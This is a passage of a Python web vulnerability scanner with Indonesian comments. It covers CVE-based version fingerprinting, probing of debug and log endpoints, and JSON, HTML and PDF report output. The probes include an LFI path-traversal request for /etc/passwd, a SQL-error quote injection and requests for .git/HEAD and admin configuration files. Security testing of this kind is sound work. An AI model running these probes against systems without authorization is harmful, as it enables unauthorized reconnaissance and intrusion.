                "1.4.4": ["CVE-2011-4969"],
                "1.7.2": ["CVE-2012-6708"],
                "2.0.3": ["CVE-2015-9251", "CVE-2016-10707"],
                "3.0.0": ["CVE-2016-7103", "CVE-2016-10706"]
            },
            "php": {
                "5.6.30": ["CVE-2017-11149", "CVE-2017-11150", "CVE-2017-11152"],
                "7.0.20": ["CVE-2017-11150", "CVE-2017-11152"],
                "7.1.7": ["CVE-2017-11150", "CVE-2017-11152"],
                "7.2.24": ["CVE-2019-11043"],
                "7.3.11": ["CVE-2019-11043"],
                "7.4.0": ["CVE-2020-7067", "CVE-2020-7068"]
            },
            "drupal": {
                "7.8": ["CVE-2018-7600", "CVE-2018-7602"],
                "8.5.11": ["CVE-2019-6340"],
                "8.6.10": ["CVE-2019-6340"],
                "9.0.11": ["CVE-2021-3426"]
            },
            "wordpress": {
                "4.9.8": ["CVE-2018-16261", "CVE-2018-16262", "CVE-2018-16263"],
                "5.0.1": ["CVE-2019-16222", "CVE-2019-16223", "CVE-2019-16224"],
                "5.2.3": ["CVE-2019-16225", "CVE-2019-16226"]
            }
        }

        try:
            response = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            response_text = response.text.lower()
            headers = response.headers

            found_components = []

            # Periksa headers untuk informasi versi
            for header_name, header_value in headers.items():
                for component, pattern in version_patterns.items():
                    import re
                    matches = re.findall(pattern, header_value.lower())
                    if matches:
                        for match in matches:
                            if isinstance(match, tuple):
                                version = match[0] if match[0] else match[1] if len(match) > 1 else None
                            else:
                                version = match
                            if version:
                                version = version.strip()
                                if component in vulnerable_versions:
                                    if version in vulnerable_versions[component]:
                                        # Cek CVE untuk komponen ini
                                        cves = cve_database.get(component, {}).get(version, [])
                                        cve_info = f" (CVE: {', '.join(cves)})" if cves else ""
                                        found_components.append({
                                            "component": f"{component} {version}",
                                            "cve": cves,
                                            "severity": "High" if cves else "Medium"
                                        })
                                        print(GREEN + f"[Vulnerable Component] {component} version {version}{cve_info} found in headers" + RESET)
                                    else:
                                        print(YELLOW + f"[Component Found] {component} version {version} in headers" + RESET)

            # Periksa konten halaman untuk informasi versi
            for component, pattern in version_patterns.items():
                matches = re.findall(pattern, response_text)
                if matches:
                    for match in matches:
                        if isinstance(match, tuple):
                            version = match[0] if match[0] else match[1] if len(match) > 1 else None
                        else:
                            version = match
                        if version:
                            version = version.strip()
                            if component in vulnerable_versions:
                                if version in vulnerable_versions[component]:
                                    # Cek CVE untuk komponen ini
                                    cves = cve_database.get(component, {}).get(version, [])
                                    cve_info = f" (CVE: {', '.join(cves)})" if cves else ""
                                    found_components.append({
                                        "component": f"{component} {version}",
                                        "cve": cves,
                                        "severity": "High" if cves else "Medium"
                                    })
                                    print(GREEN + f"[Vulnerable Component] {component} version {version}{cve_info} found in page content" + RESET)
                                else:
                                    print(YELLOW + f"[Component Found] {component} version {version} in page content" + RESET)

            # Cek file-file versi umum seperti readme, changelog
            version_files = [
                "/README.txt", "/readme.txt", "/README.md", "/readme.md",
                "/CHANGELOG.txt", "/changelog.txt", "/CHANGELOG.md", "/changelog.md",
                "/version.txt", "/VERSION.txt", "/composer.json", "/package.json",
                "/.git/HEAD", "/wp-admin/includes/update-core.php", "/admin/config.php"
            ]

            for file_path in version_files:
                try:
                    file_response = self.session.get(self.target_url + file_path, timeout=self.timeout, verify=False)
                    if file_response.status_code == 200:
                        file_content = file_response.text.lower()
                        for component, pattern in version_patterns.items():
                            matches = re.findall(pattern, file_content)
                            if matches:
                                for match in matches:
                                    if isinstance(match, tuple):
                                        version = match[0] if match[0] else match[1] if len(match) > 1 else None
                                    else:
                                        version = match
                                    if version:
                                        version = version.strip()
                                        if component in vulnerable_versions:
                                            if version in vulnerable_versions[component]:
                                                # Cek CVE untuk komponen ini
                                                cves = cve_database.get(component, {}).get(version, [])
                                                cve_info = f" (CVE: {', '.join(cves)})" if cves else ""
                                                found_components.append({
                                                    "component": f"{component} {version}",
                                                    "cve": cves,
                                                    "severity": "High" if cves else "Medium"
                                                })
                                                print(GREEN + f"[Vulnerable Component] {component} version {version}{cve_info} found in {file_path}" + RESET)

                except:
                    continue

            if found_components:
                # Format hasil untuk disimpan
                formatted_components = []
                for comp in found_components:
                    if isinstance(comp, dict):
                        formatted_components.append(comp)
                    else:
                        # Jika format lama, konversi ke format baru
                        formatted_components.append({
                            "component": comp,
                            "cve": [],
                            "severity": "Medium"
                        })

                self.results.setdefault("known_vulnerabilities", []).extend(formatted_components)
                return True
            else:
                print(YELLOW + "[No Components with Known Vulnerabilities Found]" + RESET)
                return False

        except Exception as e:
            print(RED + f"Error checking for known vulnerabilities: {e}" + RESET)
            return False

    # === NEW: Insufficient Logging & Monitoring Check ===
    def test_insufficient_logging_monitoring(self):
        print(BLUE + "\n[+] Checking for Insufficient Logging & Monitoring..." + RESET)

        # Potongan kode untuk mencari error log, debug info, dan informasi sensitif
        sensitive_indicators = [
            "error_log", "debug", "stack trace", "traceback", "exception",
            "sql error", "database error", "pdo", "mysql", "mysqli",
            "file not found", "internal server error", "500", "404",
            "deprecated", "warning", "fatal error", "notice",
            "x-debug-token", "x-debug-id", "x-trace-id",
            "server info", "system info", "phpinfo", "environment",
            "config", "setting", "token", "secret", "api_key", "password",
            "username", "email", "ssn", "credit card", "phone"
        ]

        # Endpoint umum yang mungkin menampilkan error atau info sensitif
        test_endpoints = [
            "/error", "/debug", "/logs", "/log", "/admin/log", "/admin/logs",
            "/admin/error", "/admin/debug", "/info", "/admin/info", "/system",
            "/admin/system", "/debug/pprof", "/metrics", "/actuator", "/actuator/health",
            "/server-status", "/status", "/admin/status", "/stats", "/admin/stats",
            "/api/status", "/api/health", "/health", "/healthz", "/readiness"
        ]

        findings = []

        # Periksa halaman utama untuk indikator log atau debug
        try:
            main_response = self.session.get(self.target_url, timeout=self.timeout, verify=False)

            # Periksa apakah ada indikator sensitif di halaman utama
            for indicator in sensitive_indicators:
                if indicator in main_response.text.lower():
                    print(GREEN + f"[Logging/Monitoring Issue] Found '{indicator}' in main page" + RESET)
                    findings.append(f"Found '{indicator}' in main page")

        except Exception as e:
            print(RED + f"Error checking main page for logging indicators: {e}" + RESET)

        # Coba endpoint khusus yang mungkin menampilkan log atau info sistem
        for endpoint in test_endpoints:
            try:
                test_url = self.target_url.rstrip("/") + endpoint
                response = self.session.get(test_url, timeout=self.timeout, verify=False)

                if response.status_code in [200, 403, 401]:  # Akses diperbolehkan atau forbidden menunjukkan keberadaan
                    found_indicators = []
                    for indicator in sensitive_indicators:
                        if indicator in response.text.lower():
                            found_indicators.append(indicator)

                    if found_indicators:
                        print(GREEN + f"[Logging/Monitoring Issue] Found indicators {found_indicators} at {test_url}" + RESET)
                        findings.extend([f"Found '{ind}' at {test_url}" for ind in found_indicators])
                    elif response.status_code == 200 and len(response.text) > 1000:  # Respons besar mungkin berisi log
                        print(YELLOW + f"[Potential Logging] Large response from {test_url} (size: {len(response.text)})" + RESET)
                        findings.append(f"Large response from {test_url} (size: {len(response.text)})")

            except Exception:
                continue

        # Coba membuat kondisi error untuk memeriksa apakah pesan error detail ditampilkan
        error_test_endpoints = [
            "/nonexistentpage12345",  # Halaman yang tidak ada
            "/?id='",  # Potensi SQL error
            "/test.php?file=../../../etc/passwd",  # Potensi LFI error
        ]

        for endpoint in error_test_endpoints:
            try:
                test_url = self.target_url.rstrip("/") + endpoint
                response = self.session.get(test_url, timeout=self.timeout, verify=False)

                # Cek apakah error message ditampilkan
                error_keywords = ["error", "exception", "traceback", "stack trace", "fatal", "warning", "deprecated"]
                error_found = False
                for keyword in error_keywords:
                    if keyword in response.text.lower():
                        error_found = True
                        break

                if error_found and response.status_code >= 400:
                    print(GREEN + f"[Logging/Monitoring Issue] Detailed error message found at {test_url}" + RESET)
                    findings.append(f"Detailed error message at {test_url}")

            except Exception:
                continue

        # Cek untuk header security yang terkait dengan logging
        try:
            response = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            headers_to_check = [
                "x-powered-by", "server", "x-aspnet-version", "x-generator",
                "x-debug-token", "x-debug-id", "x-trace-id", "x-request-id"
            ]

            for header in headers_to_check:
                if header in response.headers:
                    print(YELLOW + f"[Information Disclosure in Headers] Found '{header}' header: {response.headers[header]}" + RESET)
                    findings.append(f"Header '{header}': {response.headers[header]}")

        except Exception as e:
            print(RED + f"Error checking headers: {e}" + RESET)

        if findings:
            self.results.setdefault("insufficient_logging_monitoring", []).extend(findings)
            print(GREEN + "[+] Insufficient Logging & Monitoring issues found" + RESET)
            return True
        else:
            print(YELLOW + "[No Insufficient Logging & Monitoring Issues Found]" + RESET)
            return False

    def generate_pdf_report(self, output_file="vulnerability_report.pdf"):
        """Generate a comprehensive PDF report"""
        print(BLUE + "\n[+] Generating PDF Report..." + RESET)

        # Prepare data for PDF report
        enhanced_results = {}
        for category, findings in self.results.items():
            if isinstance(findings, list):
                enhanced_findings = []
                for finding in findings:
                    severity = self._get_severity_for_category(category)

                    if isinstance(finding, dict):
                        if category == "known_vulnerabilities":
                            enhanced_findings.append({
                                "component": finding.get("component", str(finding)),
                                "cve": finding.get("cve", []),
                                "severity": finding.get("severity", severity),
                                "description": f"Component {finding.get('component', '')} has known vulnerabilities with CVEs: {', '.join(finding.get('cve', []) if finding.get('cve') else [])}",
                                "type": "known_vulnerabilities"
                            })
                        else:
                            enhanced_findings.append({
                                "url": finding.get("url", str(finding)),
                                "severity": finding.get("severity", severity),
                                "type": "other"
                            })
                    else:
                        enhanced_findings.append({
                            "url": finding if isinstance(finding, str) else str(finding),
                            "severity": severity,
                            "type": "other"
                        })
                enhanced_results[category] = enhanced_findings
            else:
                severity = self._get_severity_for_category(category)
                enhanced_results[category] = {
                    "value": findings,
                    "severity": severity
                }

        report_data = {
            "target": self.target_url,
            "scan_time": time.strftime("%Y-%m-%d %H:%M:%S"),
            "results": enhanced_results
        }

        # Create PDF
        doc = SimpleDocTemplate(output_file, pagesize=A4)
        story = []
        styles = getSampleStyleSheet()

        # Title
        title_style = ParagraphStyle(
            'CustomTitle',
            parent=styles['Heading1'],
            fontSize=24,
            spaceAfter=30,
            alignment=1,  # Center alignment
            textColor=colors.red
        )
        title = Paragraph("Vulnerability Assessment Report", title_style)
        story.append(title)

        # Summary
        summary_data = [
            ["Target:", report_data["target"]],
            ["Scan Time:", report_data["scan_time"]]
        ]
        summary_table = Table(summary_data, colWidths=[2*inch, 4*inch])
        summary_table.setStyle(TableStyle([
            ('BACKGROUND', (0, 0), (0, -1), colors.lightgrey),
            ('TEXTCOLOR', (0, 0), (-1, -1), colors.black),
            ('ALIGN', (0, 0), (-1, -1), 'LEFT'),
            ('FONTNAME', (0, 0), (-1, -1), 'Helvetica'),
            ('FONTSIZE', (0, 0), (-1, -1), 12),
            ('GRID', (0, 0), (-1, -1), 1, colors.black)
        ]))
        story.append(summary_table)
        story.append(Spacer(1, 20))

        # Add each category
        for category, findings in report_data["results"].items():
            # Category title
            category_title = Paragraph(category.replace('_', ' ').title(), styles['Heading2'])
            story.append(category_title)

            # Check if it's a special type of result
            if category == 'security_headers':
                if isinstance(findings.get('value'), dict):
                    for header, value in findings['value'].items():
                        severity = findings.get('severity', 'Unknown')
                        row_data = [
                            [Paragraph(f"<b>Header:</b> {header}", styles['Normal'])],
                            [Paragraph(f"<b>Value:</b> {value}", styles['Normal'])],
                            [Paragraph(f"<b>Severity:</b> {severity}", styles['Normal'])]
                        ]
                        header_table = Table(row_data, colWidths=[5.5*inch])
                        header_table.setStyle(TableStyle([
                            ('GRID', (0, 0), (-1, -1), 1, colors.black),
                            ('LEFTPADDING', (0, 0), (-1, -1), 10),
                            ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                            ('TOPPADDING', (0, 0), (-1, -1), 5),
                            ('BOTTOMPADDING', (0, 0), (-1, -1), 5),
                            ('BACKGROUND', (0, 0), (-1, 0), colors.lightblue if severity == 'Low' else
                                              colors.orange if severity in ['Medium', 'High'] else
                                              colors.red if severity == 'Critical' else colors.white)
                        ]))
                        story.append(header_table)
                        story.append(Spacer(1, 10))
            elif category == 'known_vulnerabilities':
                if findings:
                    for finding in findings:
                        severity = finding.get('severity', 'Unknown')
                        cve_text = ', '.join(finding.get('cve', [])) if finding.get('cve') else 'None'
                        row_data = [
                            [Paragraph(f"<b>Component:</b> {finding.get('component', '')}", styles['Normal'])],
                            [Paragraph(f"<b>CVEs:</b> {cve_text}", styles['Normal'])],
                            [Paragraph(f"<b>Severity:</b> {severity}", styles['Normal'])],
                            [Paragraph(f"<b>Description:</b> {finding.get('description', '')}", styles['Normal'])]
                        ]
                        vuln_table = Table(row_data, colWidths=[5.5*inch])
                        vuln_table.setStyle(TableStyle([
                            ('GRID', (0, 0), (-1, -1), 1, colors.black),
                            ('LEFTPADDING', (0, 0), (-1, -1), 10),
                            ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                            ('TOPPADDING', (0, 0), (-1, -1), 5),
                            ('BOTTOMPADDING', (0, 0), (-1, -1), 5),
                            ('BACKGROUND', (0, 0), (-1, 0), colors.lightblue if severity == 'Low' else
                                              colors.orange if severity in ['Medium', 'High'] else
                                              colors.red if severity == 'Critical' else colors.white)
                        ]))
                        story.append(vuln_table)
                        story.append(Spacer(1, 10))
                else:
                    story.append(Paragraph("No known vulnerable components found", styles['Normal']))
                    story.append(Spacer(1, 10))
            elif category in ['clickjacking', 'rate_limiting']:
                story.append(Paragraph(f"Status: {findings.get('value', 'Unknown')}", styles['Normal']))
                story.append(Spacer(1, 10))
            else:
                if findings:
                    for finding in findings:
                        severity = finding.get('severity', 'Unknown')
                        if finding.get('url'):
                            content = finding['url']
                        else:
                            content = str(finding)

                        row_data = [
                            [Paragraph(f"<b>URL:</b> {content}", styles['Normal'])],
                            [Paragraph(f"<b>Severity:</b> {severity}", styles['Normal'])]
                        ]
                        finding_table = Table(row_data, colWidths=[5.5*inch])
                        finding_table.setStyle(TableStyle([
                            ('GRID', (0, 0), (-1, -1), 1, colors.black),
                            ('LEFTPADDING', (0, 0), (-1, -1), 10),
                            ('RIGHTPADDING', (0, 0), (-1, -1), 10),
                            ('TOPPADDING', (0, 0), (-1, -1), 5),
                            ('BOTTOMPADDING', (0, 0), (-1, -1), 5),
                            ('BACKGROUND', (0, 0), (-1, 0), colors.lightblue if severity == 'Low' else
                                              colors.orange if severity in ['Medium', 'High'] else
                                              colors.red if severity == 'Critical' else colors.white)
                        ]))
                        story.append(finding_table)
                        story.append(Spacer(1, 10))
                else:
                    story.append(Paragraph("No vulnerabilities found in this category", styles['Normal']))
                    story.append(Spacer(1, 10))

            story.append(PageBreak())  # Add page break after each category

        # Build PDF
        doc.build(story)
        print(GREEN + f"PDF report saved to {output_file}" + RESET)

    def generate_html_report(self, output_file="vulnerability_report.html"):
        """Generate a comprehensive HTML report"""
        print(BLUE + "\n[+] Generating HTML Report..." + RESET)

        # Prepare data for HTML report
        enhanced_results = {}
        for category, findings in self.results.items():
            if isinstance(findings, list):
                enhanced_findings = []
                for finding in findings:
                    severity = self._get_severity_for_category(category)

                    if isinstance(finding, dict):
                        if category == "known_vulnerabilities":
                            enhanced_findings.append({
                                "component": finding.get("component", str(finding)),
                                "cve": finding.get("cve", []),
                                "severity": finding.get("severity", severity),
                                "description": f"Component {finding.get('component', '')} has known vulnerabilities with CVEs: {', '.join(finding.get('cve', []) if finding.get('cve') else [])}",
                                "type": "known_vulnerabilities"
                            })
                        else:
                            enhanced_findings.append({
                                "url": finding.get("url", str(finding)),
                                "severity": finding.get("severity", severity),
                                "type": "other"
                            })
                    else:
                        enhanced_findings.append({
                            "url": finding if isinstance(finding, str) else str(finding),
                            "severity": severity,
                            "type": "other"
                        })
                enhanced_results[category] = enhanced_findings
            else:
                severity = self._get_severity_for_category(category)
                enhanced_results[category] = {
                    "value": findings,
                    "severity": severity
                }

        report_data = {
            "target": self.target_url,
            "scan_time": time.strftime("%Y-%m-%d %H:%M:%S"),
            "results": enhanced_results
        }

        # HTML template
        html_template = Template("""
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Vulnerability Assessment Report - {{ report.target }}</title>
    <style>
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            line-height: 1.6;
            margin: 0;
            padding: 20px;
            background-color: #f5f5f5;
            color: #333;
        }
        .container {
            max-width: 1200px;
            margin: 0 auto;
            background-color: white;
            padding: 30px;
            border-radius: 8px;
            box-shadow: 0 0 20px rgba(0, 0, 0, 0.1);
        }
        h1 {
            color: #d32f2f;
            text-align: center;
            border-bottom: 3px solid #d32f2f;
            padding-bottom: 15px;
        }
        .summary {
            background-color: #f9f9f9;
            padding: 15px;
            border-radius: 5px;
            margin-bottom: 20px;
        }
        .summary-item {
            margin-bottom: 5px;
        }
        .critical { color: #d32f2f; font-weight: bold; }
        .high { color: #f57c00; font-weight: bold; }
        .medium { color: #f57c00; font-weight: bold; }
        .low { color: #5d4037; font-weight: bold; }
        .category {
            margin-bottom: 25px;
            border: 1px solid #e0e0e0;
            border-radius: 5px;
            padding: 15px;
        }
        .category-title {
            font-size: 1.4em;
            color: #1976d2;
            border-bottom: 2px solid #1976d2;
            padding-bottom: 8px;
            margin-top: 0;
        }
        .finding {
            margin: 10px 0;
            padding: 10px;
            border-left: 4px solid #ccc;
        }
        .finding.critical { border-left-color: #d32f2f; background-color: #ffebee; }
        .finding.high { border-left-color: #f57c00; background-color: #ffe0b2; }
        .finding.medium { border-left-color: #ffb300; background-color: #fff8e1; }
        .finding.low { border-left-color: #5d4037; background-color: #efebe9; }
        .severity-tag {
            display: inline-block;
            padding: 2px 8px;
            border-radius: 12px;
            font-size: 0.8em;
            font-weight: bold;
        }
        .cve-list {
            margin-top: 5px;
            font-size: 0.9em;
        }
        .no-findings {
            color: #4caf50;
            font-style: italic;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>Vulnerability Assessment Report</h1>

        <div class="summary">
            <div class="summary-item"><strong>Target:</strong> {{ report.target }}</div>
            <div class="summary-item"><strong>Scan Time:</strong> {{ report.scan_time }}</div>
        </div>

        {% for category, findings in report.results.items() %}
        <div class="category">
            <h2 class="category-title">{{ category.replace('_', ' ').title() }}</h2>

            {% if category == 'security_headers' %}
                {% if findings.get('value') %}
                    {% for header, value in findings.value.items() %}
                        <div class="finding {{ findings.severity|lower }}">
                            <span class="severity-tag {{ findings.severity|lower }}">{{ findings.severity }}</span>
                            <strong>{{ header }}:</strong> {{ value }}
                        </div>
                    {% endfor %}
                {% endif %}
            {% elif category == 'known_vulnerabilities' %}
                {% if findings %}
                    {% for finding in findings %}
                        <div class="finding {{ finding.severity|lower }}">
                            <span class="severity-tag {{ finding.severity|lower }}">{{ finding.severity }}</span>
                            {% if finding.type == 'known_vulnerabilities' %}
                                <strong>Component:</strong> {{ finding.component }}<br>
                                <strong>CVEs:</strong>
                                {% if finding.cve %}
                                    {% for cve in finding.cve %}
                                        <span class="cve-list">{{ cve }}</span>{% if not loop.last %}, {% endif %}
                                    {% endfor %}
                                {% else %}
                                    None
                                {% endif %}<br>
                                <strong>Description:</strong> {{ finding.description }}
                            {% else %}
                                <strong>URL:</strong> {{ finding.url }}
                            {% endif %}
                        </div>
                    {% endfor %}
                {% else %}
                    <div class="no-findings">No known vulnerable components found</div>
                {% endif %}
            {% elif category in ['clickjacking', 'rate_limiting'] %}
                <div class="finding">
                    <strong>Status:</strong> {{ findings.value }}
                </div>
            {% else %}
                {% if findings %}
                    {% for finding in findings %}
                        <div class="finding {{ finding.severity|lower }}">
                            <span class="severity-tag {{ finding.severity|lower }}">{{ finding.severity }}</span>
                            {% if finding.url %}
                                <strong>URL:</strong> {{ finding.url }}
                            {% else %}
                                {{ finding }}
                            {% endif %}
                        </div>
                    {% endfor %}
                {% else %}
                    <div class="no-findings">No vulnerabilities found in this category</div>
                {% endif %}
            {% endif %}
        </div>
        {% endfor %}

        <div style="text-align: center; margin-top: 30px; color: #777; font-size: 0.9em;">
            <p>Generated by Kobe Crack - Enhanced Vulnerability Assessment Script</p>
        </div>
    </div>
</body>
</html>
        """)

        html_content = html_template.render(report=report_data)

        with open(output_file, 'w', encoding='utf-8') as f:
            f.write(html_content)

        print(GREEN + f"HTML report saved to {output_file}" + RESET)

    # === NEW: Report Generation ===
    def generate_report(self, output_file="vulnerability_report.json", report_format="json"):
        print(BLUE + "\n[+] Generating Report..." + RESET)

        if report_format.lower() == "html":
            self.generate_html_report(output_file)
            return
        elif report_format.lower() == "pdf":
            self.generate_pdf_report(output_file)
            return

        # Tambahkan informasi severity ke hasil
        enhanced_results = {}
        for category, findings in self.results.items():
            if isinstance(findings, list):
                enhanced_findings = []
                for finding in findings:
                    # Tentukan severity berdasarkan kategori
                    severity = self._get_severity_for_category(category)

                    # Jika finding adalah string (format lama) atau dict (format baru untuk known_vulnerabilities)
                    if isinstance(finding, dict):
                        # Format baru untuk known_vulnerabilities
                        if category == "known_vulnerabilities":
                            enhanced_findings.append({
                                "component": finding.get("component", str(finding)),
                                "cve": finding.get("cve", []),
                                "severity": finding.get("severity", severity),
                                "description": f"Component {finding.get('component', '')} has known vulnerabilities with CVEs: {', '.join(finding.get('cve', []))}"
                            })
                        else:
                            # Format umum untuk dict lainnya
                            enhanced_findings.append({
                                "url": finding.get("url", str(finding)),
                                "severity": finding.get("severity", severity)
                            })
                    else:
                        # Format lama: string
                        enhanced_findings.append({
                            "url": finding if isinstance(finding, str) else str(finding),
                            "severity": severity
                        })
                enhanced_results[category] = enhanced_findings
            else:
                # Jika bukan list, mungkin nilai tunggal seperti string
                severity = self._get_severity_for_category(category)
                enhanced_results[category] = {
                    "value": findings,
                    "severity": severity
                }

        report = {
            "target": self.target_url,
            "scan_time": time.strftime("%Y-%m-%d %H:%M:%S"),
            "results": enhanced_results
        }

        with open(output_file, 'w') as f:
            json.dump(report, f, indent=4)

        print(GREEN + f"Report saved to {output_file}" + RESET)

    def _get_severity_for_category(self, category):
        """Menentukan tingkat keparahan berdasarkan kategori kerentanan"""
        severity_map = {
            # Tingkat Kritis
            "sql_injection": "Critical",
            "xxe": "Critical",
            "lfi": "Critical",

            # Tingkat Tinggi
            "command_injection": "High",
            "xss": "High",
            "ssrf": "High",
            "insecure_deserialization": "High",
            "auth_vulnerabilities": "High",
            "known_vulnerabilities": "High",  # Tinggi karena bisa mengandung CVE

            # Tingkat Sedang
            "open_redirect": "Medium",
            "csrf_vulnerable": "Medium",
            "clickjacking": "Medium",

            # Tingkat Rendah
            "information_disclosure": "Low",
            "rate_limiting": "Low",
            "security_headers": "Low",
            "insufficient_logging_monitoring": "Low",

            # Direktori yang ditemukan biasanya rendah hingga sedang tergantung isinya
            "directories": "Medium"
        }

        # Jika tidak ditemukan dalam peta, default ke Medium
        return severity_map.get(category, "Medium")

    # === Main Scanning Function ===
    def run_all_tests(self):
        print(f"Target: {self.target_url}")
        print(f"Max Threads: {self.max_threads}")
        print(f"Timeout: {self.timeout}s")
        print(f"Verbose: {self.verbose}")
        
        if not self.check_status():
            print(RED + "Target tidak merespons. Keluar..." + RESET)
            sys.exit(1)

        print(GREEN + "[+] Target aktif. Mulai pengujian menyeluruh..." + RESET)

        # Jalankan semua tes
        self.test_sql_injection()
        self.test_xss()
        self.test_lfi()
        self.scan_directories()
        self.check_headers()
        self.test_csrf()
        self.test_open_redirect()
        self.test_clickjacking()
        self.test_ssrf()
        self.test_command_injection()
        self.test_xxe()
        self.test_insecure_deserialization()
        self.test_known_vulnerabilities()
        self.test_insufficient_logging_monitoring()
        self.test_auth_vulnerabilities()
        self.test_information_disclosure()
        self.test_rate_limit()

        print(BLUE + "\n[+] Semua pengujian selesai." + RESET)

def main():
    parser = argparse.ArgumentParser(description='Enhanced Vulnerability Assessment Script')
    parser.add_argument('url', help='Target URL to scan')
    parser.add_argument('-t', '--threads', type=int, default=5, help='Maximum number of threads (default: 5)')
    parser.add_argument('-o', '--timeout', type=int, default=10, help='Request timeout in seconds (default: 10)')
    parser.add_argument('-v', '--verbose', action='store_true', help='Enable verbose output')
    parser.add_argument('-r', '--report', type=str, default='vulnerability_report.json', help='Report output file (default: vulnerability_report.json)')
    parser.add_argument('--format', choices=['json', 'html', 'pdf'], default='json', help='Report format: json, html, or pdf (default: json)')
    parser.add_argument('--all-formats', action='store_true', help='Generate reports in all formats (JSON, HTML, and PDF)')

    args = parser.parse_args()

    scanner = VulnerabilityScanner(args.url, max_threads=args.threads, timeout=args.timeout, verbose=args.verbose)
    scanner.banner()
    scanner.run_all_tests()

    # Generate report
    if args.all_formats:
        # Generate all formats
        base_filename = args.report.rsplit('.', 1)[0]  # Remove extension if present

        # Generate JSON report
        scanner.generate_report(f"{base_filename}.json", "json")

        # Generate HTML report
        scanner.generate_report(f"{base_filename}.html", "html")

        # Generate PDF report
        scanner.generate_report(f"{base_filename}.pdf", "pdf")
    else:
        scanner.generate_report(args.report, args.format)

if __name__ == "__main__":
    main()